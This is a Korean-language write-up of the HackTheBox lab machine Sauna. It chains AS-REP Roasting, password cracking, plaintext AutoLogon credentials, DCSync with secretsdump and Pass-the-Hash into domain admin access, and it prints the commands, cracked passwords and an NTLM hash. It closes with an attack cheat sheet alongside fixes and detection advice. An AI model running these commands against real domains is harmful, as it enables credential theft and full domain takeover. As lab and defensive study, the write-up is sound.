---
title: HTB_SAUNA_AD
date: 2026-12-25 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - active-directory
  - as-rep-roasting
  - dcsync
  - pass-the-hash
  - windows
toc: true
---

대상 IP: 10.129.159.127
도메인: EGOTISTICAL-BANK.LOCAL
날짜: 2026-12-25

---

## 1.0 Report – High-Level Summary

Sauna는 Windows Server 2019 기반의 Active Directory 도메인 컨트롤러(DC)이다. 익명 열거가 차단된 상태에서 공개 웹사이트의 "Meet The Team" 페이지에 노출된 직원 실명을 수집하고, 이를 도메인 계정명 후보로 가공했다. 이후 Pre-Authentication이 비활성화된 `fsmith` 계정을 대상으로 **AS-REP Roasting**을 수행해 해시를 획득·크래킹해 초기 접근(foothold)을 확보했다.

권한 상승 단계에서는 레지스트리의 자동 로그인(AutoLogon) 설정에 평문으로 저장된 서비스 계정 `svc_loanmgr`의 자격증명을 발견했다. 해당 계정이 도메인 객체에 대해 **DCSync 권한(Replicating Directory Changes / -All)** 을 보유함을 BloodHound로 확인한 뒤, `secretsdump`로 Administrator의 NTLM 해시를 추출하고 **Pass-the-Hash**로 도메인 관리자 권한을 획득했다.

최종적으로 단일 사용자 입력(초기 자격증명) 없이 OSINT → 설정 오류 체인만으로 도메인 완전 장악(Domain Admin)에 도달했다.

### 1.1 Report – Recommendations

| 취약점                                         | 조치 방안                                                                     |
| ------------------------------------------- | ------------------------------------------------------------------------- |
| AS-REP Roasting (`fsmith`, Pre-Auth 비활성화)   | 모든 도메인 계정에 Kerberos Pre-Authentication을 강제하고, 꼭 필요한 경우만 예외 적용. 복잡한 암호 적용. |
| 자동 로그인 평문 자격증명 (`Winlogon\DefaultPassword`) | `AutoAdminLogon` 비활성화 및 `DefaultPassword` 제거.                             |
| 과도한 DCSync 권한 (`svc_loanmgr`)               | 서비스 계정에 부여된 `Replicating Directory Changes` / `-All` 권한 회수.               |
| 예측 가능한 사용자명 + 약한 암호                         | 계정 명명 규칙 외부 비공개. 암호 복잡성·길이 정책 강화.                                         |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행했다.

### 2.1 Report – Information Gathering

#### 포트 스캔

빠른 스캔
```bash
nmap -Pn -p- --min-rate=5000 -T4 -oN nmap/scan01.txt $TIP
```

빠른 스캔 결과
![](/assets/img/sauna/01_scan01.png)

스캔 결과에서 열린 포트만 추출해 `ports` 변수에 등록
```bash
grep "^[0-9]" nmap/scan01.txt | cut -d'/' -f1 | paste -sd ',' > nmap/ports.txt
ports=$(cat nmap/ports.txt)
```

정밀 스캔 (서비스·버전·기본 스크립트)
```bash
nmap -sC -sV -p $ports -oN nmap/scan02.txt $TIP
```

정밀 스캔 결과
![](/assets/img/sauna/02_scan02.png)

열린 포트에서 확인된 도메인명(EGOTISTICAL-BANK.LOCAL)과 호스트명(SAUNA)을 공격 머신의 `/etc/hosts`에 등록
```bash
echo "10.129.159.127 EGOTISTICAL-BANK.LOCAL SAUNA.EGOTISTICAL-BANK.LOCAL SAUNA" | sudo tee -a /etc/hosts
```

SMB, LDAP, RPC 익명(null) 유저 열거 시도
```bash
nxc smb $TIP -u '' -p '' --users
nxc ldap $TIP -u '' -p '' --users
rpcclient -U "" -N $TIP -c "enumdomusers"
```

SMB, LDAP, RPC 익명 유저 열거 결과
```text
(Null Auth:True) / 유저 미출력
Enumerated 0 domain users: EGOTISTICAL-BANK.LOCAL
result was NT_STATUS_ACCESS_DENIED
```

#### Analysis

| PORT | STATE | SERVICE      | VERSION                                                  |
| ---- | ----- | ------------ | -------------------------------------------------------- |
| 53   | open  | domain       | Simple DNS Plus                                          |
| 80   | open  | http         | Microsoft IIS httpd 10.0                                 |
| 88   | open  | kerberos-sec | Microsoft Windows Kerberos                               |
| 135  | open  | msrpc        | Microsoft Windows RPC                                    |
| 139  | open  | netbios-ssn  | Microsoft Windows netbios-ssn                            |
| 389  | open  | ldap         | Microsoft Windows Active Directory LDAP                  |
| 445  | open  | microsoft-ds | —                                                        |
| 464  | open  | kpasswd5     | —                                                        |
| 593  | open  | ncacn_http   | Microsoft Windows RPC over HTTP 1.0                      |
| 636  | open  | tcpwrapped   | —                                                        |
| 3268 | open  | ldap         | Microsoft Windows Active Directory LDAP (Global Catalog) |
| 3269 | open  | tcpwrapped   | —                                                        |
| 5985 | open  | http         | Microsoft HTTPAPI httpd 2.0 (WinRM)                      |
| 9389 | open  | mc-nmf       | .NET Message Framing (ADWS)                              |

> 분석
> 88(kerberos), 389/636(ldap), 3268(global catalog), 464(kpasswd)가 함께 열려있어 이 머신은 Active Directory Domain Controller 임을 알 수 있다. 호스트명은 SAUNA, 도메인은 EGOTISTICAL-BANK.LOCAL (OS: Windows Server 2019)이다.
> AD 환경에서 Kerberos·LDAP 등은 IP가 아닌 이름(FQDN)을 기반으로 통신하기에 이름과IP를 `/etc/hosts`에 맵핑시켜 등록했다. 이후 열린 포트를 근거로 SMB(445), LDAP(389), RPC(135)에 익명(null) 연결로 사용자 열거를 시도했으나 세 경로 모두 거부되었다. 참고로 SMB의 경우 `signing: required`가 설정되어 있어 SMB Relay 공격은 불가했다. 익명 열거가 전부 막혔기 때문에 다음은 80번 웹 서버를 통해 정보를 수집한다.

### 2.2 Report – Service Enumeration

#### 웹 열거 (직원 실명 수집)

[http://10.129.159.127]
![](/assets/img/sauna/03_webpage.png)

curl로 홈페이지 HTML 수집 (헤더 포함)
```bash
curl -i -o html/homepage http://$TIP
```

```text
HTTP/1.1 200 OK
Content-Type: text/html
Last-Modified: Thu, 23 Jan 2020 17:14:44 GMT
Accept-Ranges: bytes
ETag: "4bdc4b9b10d2d51:0"
Server: Microsoft-IIS/10.0
Date: Sat, 26 Dec 2026 02:22:11 GMT
Content-Length: 32797

<!--
Author: W3layouts
Author URL: http://w3layouts.com
License: Creative Commons Attribution 3.0 Unported
License URL: http://creativecommons.org/licenses/by/3.0/
-->

<!DOCTYPE html>
<html lang="zxx">
...이하 생략...
```

ffuf로 디렉터리 열거 (404 필터링)
```bash
ffuf -u http://$TIP/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
```

ffuf 열거 결과
```text
css                     [Status: 301, Size: 149, Words: 9, Lines: 2, Duration: 208ms]
fonts                   [Status: 301, Size: 151, Words: 9, Lines: 2, Duration: 206ms]
images                  [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 210ms]
Images                  [Status: 301, Size: 152, Words: 9, Lines: 2, Duration: 210ms]
index.html              [Status: 200, Size: 32797, Words: 15329, Lines: 684, Duration: 210ms]
```

근무자 페이지 ("Meet The Team")
![](/assets/img/sauna/04_workers.png)

> 분석
> 디렉터리 열거에서는 정적 리소스 외에 의미 있는 정보가 발견되지 않았다. 대신 "Meet The Team" 페이지에서 직원 6명의 실명(Fergus Smith, Shaun Coins, Hugo Bear, Bowie Taylor, Sophie Driver, Steven Kerb)을 확보했다. AD의 사용자 계정명은 보통 실명을 일정한 규칙으로 변형해 생성하기 때문에 실명들을 계정명 후보로 가공하고 `impacket-GetNPUsers`로 대입해보기로 한다.

#### AS-REP Roasting

수집한 실명(`workers.txt`)을 username-anarchy로 계정명 후보로 변환
```bash
./username-anarchy -i ../workers.txt > ../users.txt
```

생성한 후보 리스트를 impacket-GetNPUsers에 대입해 AS-REP Roasting 시도
```bash
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/ -usersfile users.txt -no-pass -dc-ip $TIP
```

> 옵션 설명
> `impacket-GetNPUsers`는 Kerberos Pre-Authentication이 비활성화된 계정을 찾아 AS-REP 응답(해시)을 수집하는 도구이다. Kerberos는 존재하지 않는 계정과 존재하는 계정에 대해 다른 오류를 반환하기 때문에 비밀번호 없이 유효 계정 판별과 AS-REP 해시 획득을 동시에 수행할 수 있다.
> - `EGOTISTICAL-BANK.LOCAL/` : `도메인/사용자` 형식이며, 사용자를 비우고 `-usersfile`과 함께 쓰면 리스트 모드로 동작
> - `-usersfile users.txt` : 검사할 계정명 후보 리스트
> - `-no-pass` : 비밀번호를 묻지 않음(AS-REP 수집에는 암호 불필요)
> - `-dc-ip $TIP` : 도메인 컨트롤러 IP 지정

AS-REP Roasting 결과
![](/assets/img/sauna/05_impacket_as_rep_roasting_result.png)

> 분석
> 대부분의 후보는 `KDC_ERR_C_PRINCIPAL_UNKNOWN`(존재하지 않는 계정)을 반환했지만 `fsmith` 계정은 `$krb5asrep$` 해시를 반환했다. `fsmith`는 Pre-Authentication이 비활성화된 취약 계정이며, 이 해시는 계정 비밀번호가 암호화된 것이기에 오프라인 크래킹이 가능하다.

획득한 fsmith AS-REP 해시를 파일로 저장
```bash
vim asrep.hash
```

john + rockyou 사전으로 해시 크래킹
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt asrep.hash
```

크래킹 결과
![](/assets/img/sauna/06_hash_cracking_success.png)

> 분석
> 크래킹 결과 `fsmith`의 평문 비밀번호 `Thestrokes23`을 획득했다. 
> 자격증명 `fsmith:Thestrokes23`

#### 인증 후 재열거

획득한 자격증명으로 SMB 로그인 검증 (성공)
```bash
nxc smb $TIP -u fsmith -p 'Thestrokes23'
```

인증된 계정으로 도메인 사용자 열거 (익명 연결 때 거부)
```bash
nxc smb $TIP -u fsmith -p 'Thestrokes23' --users
```

users 열거 결과
![](/assets/img/sauna/07_smb_users_enum.png)

인증된 계정으로 공유 폴더 열거
```bash
nxc smb $TIP -u fsmith -p 'Thestrokes23' --shares
```

shares 열거 결과
![](/assets/img/sauna/08_smb_shares_enum.png)

> 분석
> 익명 연결로 불가했던 열거가 인증 후에는 성공했다. 도메인 사용자 중 기본 계정(Administrator, Guest, krbtgt)과 직원 계정(HSmith, FSmith) 외에 서비스 계정 `svc_loanmgr`을 확인했다. `svc_`로 시작하는 서비스 계정은 종종 과도한 권한을 갖고 있는 경우가 있어 권한 상승 단계의 후보로 메모했다. 공유 폴더는 SYSVOL/NETLOGON 등 도메인 기본 공유 위주로 즉시 악용 가능한 민감 파일은 찾을 수 없었다.

#### Analysis (종합)

본 머신의 침투 경로는 공개 CVE 기반 취약점이 아니라 **설정 오류(misconfiguration)** 에 기반한다. 따라서 CVE 매핑 대신 해당 설정 오류를 아래에 정리한다.

| 구분      | 설정 오류                              | 영향                           |
| ------- | ---------------------------------- | ---------------------------- |
| 초기 접근   | `fsmith` 계정 Kerberos Pre-Auth 비활성화 | AS-REP Roasting → 오프라인 크래킹   |

### 2.3 Report – Penetration

**Vulnerability Exploited:**
- AS-REP Roasting (Kerberos Pre-Authentication 비활성화) → 초기 접근
- Winlogon 자동 로그인 평문 자격증명 노출 → 수평 이동(서비스 계정 피벗)
- 과도한 DCSync 권한(Replicating Directory Changes / -All) → 수직 권한 상승

**System Vulnerable:**
- SAUNA (EGOTISTICAL-BANK.LOCAL 도메인 컨트롤러), Windows Server 2019 Build 17763

**Vulnerability Explanation:**
- Pre-Auth가 비활성화된 계정은 비밀번호 검증 이전에 계정 비밀번호로 암호화된 AS-REP를 발급받을 수 있어, 공격자가 비밀번호 없이 해시를 수집·오프라인 크래킹할 수 있다. 크래킹으로 얻은 `fsmith` 자격증명으로 WinRM 원격 쉘을 확보했다.
- 권한 상승은 레지스트리 AutoLogon 설정에 평문 저장된 `svc_loanmgr` 자격증명과, 해당 계정에 부여된 DCSync 권한의 결합으로 발생한다.

**Privilege Escalation Vulnerability:**
- `svc_loanmgr` 계정이 도메인 객체에 대해 `DS-Replication-Get-Changes` 및 `DS-Replication-Get-Changes-All` 권한을 보유 → DCSync로 Administrator를 포함한 모든 계정의 NTLM 해시 추출 가능 → Pass-the-Hash로 도메인 관리자 권한 획득

**Vulnerability Fix:**
- 전 계정 Kerberos Pre-Authentication 강제, AutoLogon 평문 자격증명 제거, 서비스 계정의 DCSync 권한 회수 및 최소권한화

**Severity (CVSS v3.1에 근거):**
- `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` → 10.0 (Critical) — 인증 없이 시작해 도메인 전체 장악에 이르는 체인

#### 초기 침투 (Initial Access)

WinRM 접속 가능 여부 확인
```bash
nxc winrm $TIP -u fsmith -p 'Thestrokes23'
```

```text
WINRM       10.129.159.127  5985   SAUNA            [*] Windows 10 / Server 2019 Build 17763 (name:SAUNA) (domain:EGOTISTICAL-BANK.LOCAL)
WINRM       10.129.159.127  5985   SAUNA            [+] EGOTISTICAL-BANK.LOCAL\fsmith:Thestrokes23 (Pwn3d!)
```

evil-winrm으로 원격 쉘 접속
```bash
evil-winrm -i $TIP -u fsmith -p 'Thestrokes23'
```

접속 성공
![](/assets/img/sauna/09_winrm_success.png)

로그인 정보 및 권한 확인
```bash
whoami
whoami /all
systeminfo
```

확인 내용
![](/assets/img/sauna/14_logon_info.png)

> 분석
> `fsmith`는 일반 도메인 사용자이다. `BUILTIN\Remote Management Users` 그룹에 속해 있어 WinRM 접속이 가능했던 것이며, 보유 권한은 `SeMachineAccountPrivilege`, `SeChangeNotifyPrivilege`, `SeIncreaseWorkingSetPrivilege`로 악용 가치가 없다(토큰/권한 기반 상승 불가). `systeminfo`는 권한 부족으로 거부되었다. 해당 계정 자체로는 직접 권한 상승이 불가능하므로, 다른 계정의 자격증명을 탐색해 피벗하는 방향으로 전환한다.

user flag 획득
```bash
*Evil-WinRM* PS C:\Users\FSmith\Desktop> type user.txt
```

user flag
![](/assets/img/sauna/10_user_flag.png)

#### 권한 상승 (Privilege Escalation)

winPEASx64.exe 업로드
```bash
upload /usr/share/peass/winpeas/winPEASx64.exe
```

업로드 실패
![](/assets/img/sauna/12_winpeas_exe_upload_fail.png)

> 분석
> winPEAS는 널리 알려진 열거 도구로 시그니처가 등록되어 있어 Windows Defender에 의해 업로드가 차단된 것으로 추정된다. 탐지 우회를 위해 `.bat` 버전으로 업로드를 재시도했다.

winPEAS.bat 업로드
```bash
upload /usr/share/peass/winpeas/winPEAS.bat
```

업로드 성공 - evil-winrm의 `upload`은 기본적으로 현재 작업 디렉터리(`C:\Users\FSmith\Documents\`)에 파일을 저장한다. 이때 발생한 산출물은 추후 House Cleaning 때 정리하도록 한다.
![](/assets/img/sauna/13_winpeas_bat_upload_success.png)

winPEAS.bat 실행
```bash
.\winPEAS.bat
```

실행 결과 - 상당수 항목이 권한 부족으로 거부됨
```text
[*] BASIC SYSTEM INFO
 [+] WINDOWS OS
   [i] Check for vulnerabilities for the OS version with the applied patches
   [?] https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#version-exploits
winPEAS.bat : Access is denied.
...생략...
C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini BUILTIN\Administrators:(F)

Access is denied.
```

> 분석
> `fsmith`의 낮은 권한과 `.bat` 버전의 기능 제약으로 winPEAS는 대부분의 항목에서 `Access denied`를 반환해 결정적 단서를 제공하지 못했다. 자동 열거는 불가능하다 판단하고 자격증명이 평문으로 남기 쉬운 레지스트리 위치를 직접 조회하기로 한다. 유력한 탐색 대상은 다음과 같다.

탐색 레지스트리 목록 (요약 - 상세내용은 Debrief 참고)
```text
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
HKCU\Software\ORL\WinVNC3\Password
```

Winlogon 자동 로그인 설정 조회
```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

결과
![](/assets/img/sauna/15_Winlogon_info.png)

> 분석
> AutoLogon 설정이 활성화되어 있어 `DefaultUserName = EGOTISTICAL-BANK\svc_loanmanager`, `DefaultPassword = Moneymakestheworldgoround!`가 평문으로 노출되었다. 이 계정으로 피벗을 수행하고 해당 계정이 가진 권한을 BloodHound로 열거해 상승 경로를 확인한다.

BloodHound 데이터 수집 (레지스트리 값 그대로인 `svc_loanmanager`로 시도)
```bash
bloodhound-python -u svc_loanmanager -p 'Moneymakestheworldgoround!' -d EGOTISTICAL-BANK.LOCAL -ns $TIP -c all
```

실패 — 존재하지 않는 계정명
![](/assets/img/sauna/16_loan_manager_fail.png)

SMB 열거에서 확인한 실제 계정명 `svc_loanmgr`로 재시도
```bash
bloodhound-python -u svc_loanmgr -p 'Moneymakestheworldgoround!' -d EGOTISTICAL-BANK.LOCAL -ns $TIP -c all
```

성공
![](/assets/img/sauna/18_loan_mgr_success.png)

BloodHound 분석 결과
![](/assets/img/sauna/17_bloodhound_result.png)

> 분석
> BloodHound 결과 `SVC_LOANMGR`가 도메인 객체 `EGOTISTICAL-BANK.LOCAL`에 대해 `GetChanges`와 `GetChangesAll` 엣지를 보유한 것을 확인했다. 두 권한이 같이 존재하면 **DCSync**가 가능하며 도메인 컨트롤러로 위장해 임의 계정(Administrator 포함)의 비밀번호 해시를 복제할 수 있다. 이 권한을 이용해 impacket-secretsdump로 해시를 추출하기로 한다.

impacket-secretsdump로 DCSync 실행 (도메인 해시 덤프)
```bash
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/svc_loanmgr:'Moneymakestheworldgoround!'@$TIP
```

실행 결과
![](/assets/img/sauna/19_impacket_secretdump.png)

추출한 Administrator NTLM 해시로 evil-winrm Pass-the-Hash 접속
```bash
evil-winrm -i $TIP -u Administrator -H 823452073d75b9d1cf70ebdf86c7f98e
```

접속 성공
![](/assets/img/sauna/20_administrator_access.png)

root flag 획득
```bash
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

내용
![](/assets/img/sauna/21_root_flag.png)

> 분석
> DCSync로 추출한 Administrator의 NTLM 해시를 이용해, 비밀번호를 모르는 상태에서도 Pass-the-Hash로 도메인 관리자 권한의 WinRM 쉘을 획득했다. 도메인 완전 장악(Domain Admin)이 완료되었다.

**Proof:**
```text
user flag: <user flag 값>
root flag: <root flag 값>
```

### 2.4 Report – House Cleaning

평가 중 타겟에 업로드한 도구 파일을 제거했다. 추가로 생성한 계정이나 지속성(persistence) 설정은 없다. HTB 머신은 세션 종료 시 초기화되나, 실제 평가 환경을 가정해 업로드 파일을 정리했다.

업로드한 winPEAS 관련 파일 삭제
```powershell
del C:\Users\FSmith\Documents\winPEASx64.exe
del C:\Users\FSmith\Documents\winPEAS.bat
```

공격 머신 측 정리 (세션/서비스 종료, 전리품 보관)
```bash
exit            # evil-winrm 세션 종료
sudo neo4j stop # BloodHound 분석 종료 후 DB 중지
```

---

## Debrief (참고용)

### 1. 윈도우 권한 상승 — 탐색할 레지스트리 체크리스트

쉘 획득 후 권한 상승 단서(자격증명·잘못된 설정)를 찾기 위해 우선 확인할 레지스트리 위치이다. 각 항목의 근거와 참고 자료를 함께 정리한다.

| 레지스트리 경로                                                                                     | 내용                                   | 확인 값                                                                        |
| -------------------------------------------------------------------------------------------- | ------------------------------------ | --------------------------------------------------------------------------- |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`                                 | 자동 로그인 설정 시 비밀번호가 평문으로 저장.           | `DefaultUserName`, `DefaultPassword`, `DefaultDomainName`, `AutoAdminLogon` |
| `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer` 및 `HKCU\...\Installer`                  | 두 값이 모두 `0x1`이면 MSI가 SYSTEM 권한으로 설치. | `AlwaysInstallElevated`                                                     |
| `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` / `RunOnce` (및 HKCU)                    | 쓰기 가능한 바이너리면 관리자 로그인 시 하이재킹 가능.      | 자동 실행 바이너리 경로                                                               |
| `HKCU\Software\ORL\WinVNC3\Password`, `HKLM\SOFTWARE\RealVNC\WinVNC4`, `...\TightVNC\Server` | VNC는 비밀번호를 약하게 난독화해 저장(복호화 가능).      | 저장된 VNC 비밀번호                                                                |
| `HKCU\Software\SimonTatham\PuTTY\Sessions`                                                   | 저장된 세션/프록시 정보로 피벗 단서 확보.             | 호스트명, 저장된 프록시 자격증명                                                          |
| `HKLM\SYSTEM\CurrentControlSet\Services\SNMP`                                                | 커뮤니티 스트링이 재사용 비밀번호인 경우가 있음.          | 커뮤니티 스트링                                                                    |
| 전체 검색: `reg query HKLM /f password /t REG_SZ /s` (및 HKCU)                                    | 표준 위치 외에 숨은 평문 자격증명 탐색(최후수단).        | "password" 포함 값 전체                                                          |

**참고 명령 (조회 예시)**
```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
reg query HKLM /f password /t REG_SZ /s
```

**레퍼런스 사이트**
- HackTricks — Windows Local Privilege Escalation: https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- MITRE ATT&CK T1552.002 — Credentials in Registry: https://attack.mitre.org/techniques/T1552/002/
- MITRE ATT&CK T1547.001 — Registry Run Keys / Startup Folder: https://attack.mitre.org/techniques/T1547/001/

> 우선순위: 1번(AutoLogon)과 2번(AlwaysInstallElevated)의 적중률이 높다. 쉘 획득 직후 이 둘을 먼저 조회하는 것을 루틴으로 삼는다.

### 2. DCSync 공격 설명

**개념**
DCSync는 도메인 컨트롤러 간 데이터 복제 프로토콜(MS-DRSR)의 `GetNCChanges` 요청을 악용하는 공격이다. 원래 DC끼리 디렉터리(비밀번호 해시 포함)를 동기화하는 정상 기능인데, 이 복제 권한을 가진 계정이면 DC로 위장해 **임의 계정의 비밀번호 해시를 복제 요청**할 수 있다.

**전제 조건 (권한)**
도메인 객체(또는 그에 준하는 범위)에 대해 다음 두 확장 권한이 필요하다.
- `DS-Replication-Get-Changes` (BloodHound 표기: `GetChanges`)
- `DS-Replication-Get-Changes-All` (BloodHound 표기: `GetChangesAll`)

두 권한이 함께 있으면 DCSync가 성립한다. 기본적으로 Domain Admins / Enterprise Admins / Domain Controllers가 보유하지만, 본 머신처럼 서비스 계정에 잘못 위임된 경우 일반 계정이 도메인을 장악하는 통로가 된다.

**영향**
- `krbtgt` 해시까지 추출 가능 → Golden Ticket 등 지속성 공격으로 확장
- Administrator 해시 추출 → Pass-the-Hash로 즉시 도메인 관리자 권한 획득

**탐지/대응**
- 비(非)DC 호스트에서 발생하는 복제 요청(이벤트 4662 등) 모니터링
- 서비스 계정에 부여된 복제 권한 정기 점검 및 회수(최소권한)

**레퍼런스**
- MITRE ATT&CK T1003.006 — OS Credential Dumping: DCSync: https://attack.mitre.org/techniques/T1003/006/
- The Hacker Recipes — DCSync: https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync

### 3. Impacket 주요 도구 사용법

Impacket은 Windows 네트워크 프로토콜을 파이썬으로 구현한 공격/점검 도구 모음이다. 본 평가에서 사용한 도구와 그 사용법을 정리한다.

**GetNPUsers — AS-REP Roasting / 사용자 열거**
```bash
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/ -usersfile users.txt -no-pass -dc-ip <DC_IP>
```
- Pre-Auth 비활성 계정 탐지 및 AS-REP 해시 수집
- 단일 계정 지정: `도메인/사용자`, 리스트 모드: `도메인/` + `-usersfile`
- 해시만 요청: `-request`, 포맷 지정: `-format hashcat|john`

**secretsdump — 자격증명/해시 덤프**
```bash
# DCSync (복제 권한 계정으로 원격 해시 덤프)
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/svc_loanmgr:'<PW>'@<DC_IP>

# Pass-the-Hash로 인증해 덤프
impacket-secretsdump -hashes :<NTLM> EGOTISTICAL-BANK.LOCAL/Administrator@<DC_IP>

# 특정 유저만 (DCSync)
impacket-secretsdump <DOMAIN>/<user>:'<PW>'@<DC_IP> -just-dc-user Administrator
```
- 출력 형식: `사용자:RID:LM해시:NT해시:::` — 마지막 NT 해시를 PtH에 사용
- `-just-dc` : NTDS(도메인) 해시만, `-just-dc-user` : 특정 계정만

**원격 명령 실행 / 쉘 (관리자급 자격증명 보유 시)**
```bash
impacket-psexec   <DOMAIN>/Administrator:'<PW>'@<IP>     # SYSTEM 쉘(서비스 생성)
impacket-wmiexec  <DOMAIN>/Administrator:'<PW>'@<IP>     # WMI 기반, 조용함
impacket-smbexec  <DOMAIN>/Administrator:'<PW>'@<IP>     # SMB 기반
# Pass-the-Hash 인증
impacket-wmiexec -hashes :<NTLM> <DOMAIN>/Administrator@<IP>
```

**Kerberoasting (참고 — 서비스 계정 SPN 해시 수집)**
```bash
impacket-GetUserSPNs <DOMAIN>/<user>:'<PW>' -dc-ip <DC_IP> -request
```

**레퍼런스**
- Impacket (GitHub): https://github.com/fortra/impacket
- The Hacker Recipes — AD movement: https://www.thehacker.recipes/ad/movement/

### 4. 시계 오차(clock-skew)와 Kerberos

Kerberos는 티켓의 타임스탬프를 검증하므로, 공격 호스트와 도메인 컨트롤러(DC)의 시간 차이가 허용치(기본 5분)를 넘으면 인증이 `KRB_AP_ERR_SKEW` 오류로 실패할 수 있다. AD 대상 작업(AS-REP Roasting, Kerberoasting, secretsdump 등) 중 이 오류가 나타나면 DC 시간에 맞춘 뒤 재시도한다.
```bash
sudo ntpdate <DC_IP>          # DC 시간으로 시스템 시계 동기화
# 시스템 시계를 바꾸고 싶지 않다면 faketime으로 해당 명령만 DC 시간으로 실행
```

### 5. Pass-the-Hash (PtH)

**개념**
Windows의 NTLM 인증은 평문 비밀번호가 아니라 비밀번호의 NT 해시를 그대로 사용해 사용자를 인증한다. 따라서 계정의 NT 해시만 확보하면 평문 비밀번호를 모르거나 크래킹하지 못해도, 그 해시를 "비밀번호 대신" 제출해 인증을 통과할 수 있다.

**AS-REP 크래킹과의 차이 (왜 Administrator는 크래킹이 필요 없었나)**
초기 접근에서 얻은 `fsmith`의 AS-REP 해시는 비밀번호로 암호화된 값이라 로그인에 바로 쓸 수 없어 오프라인 크래킹으로 평문(`Thestrokes23`)을 복원해야 했다. 반면 `secretsdump`로 얻은 Administrator의 NT 해시는 크래킹 없이 그대로 인증 재료로 쓸 수 있다. NTLM이 해시를 인증에 사용하기 때문에, 평문 비밀번호를 몰라도 해시만으로 로그인이 성립한다.

**본 평가에서의 적용**
DCSync로 추출한 Administrator의 NT 해시(`823452073d75b9d1cf70ebdf86c7f98e`)를 evil-winrm의 `-H` 옵션에 넣어, 비밀번호 없이 도메인 관리자 WinRM 쉘을 획득했다.
```bash
evil-winrm -i <DC_IP> -u Administrator -H <NTLM_HASH>
# impacket 계열도 -hashes :<NTLM> 로 동일하게 PtH 가능
impacket-wmiexec -hashes :<NTLM> <DOMAIN>/Administrator@<IP>
```

**전제/한계**
- NTLM 인증 경로(SMB, WinRM 등)에서 동작한다. Kerberos 전용(AES)·NTLM 비활성 환경에서는 Pass-the-Ticket / Overpass-the-Hash 등 다른 기법이 필요하다.
- 로컬 Administrator 해시가 재사용되는 경우, 동일 이미지의 다른 호스트로 횡적 이동(lateral movement)이 가능하다.

**레퍼런스**
- MITRE ATT&CK T1550.002 — Use Alternate Authentication Material: Pass the Hash: https://attack.mitre.org/techniques/T1550/002/
- The Hacker Recipes — Pass the Hash: https://www.thehacker.recipes/ad/movement/ntlm/pth
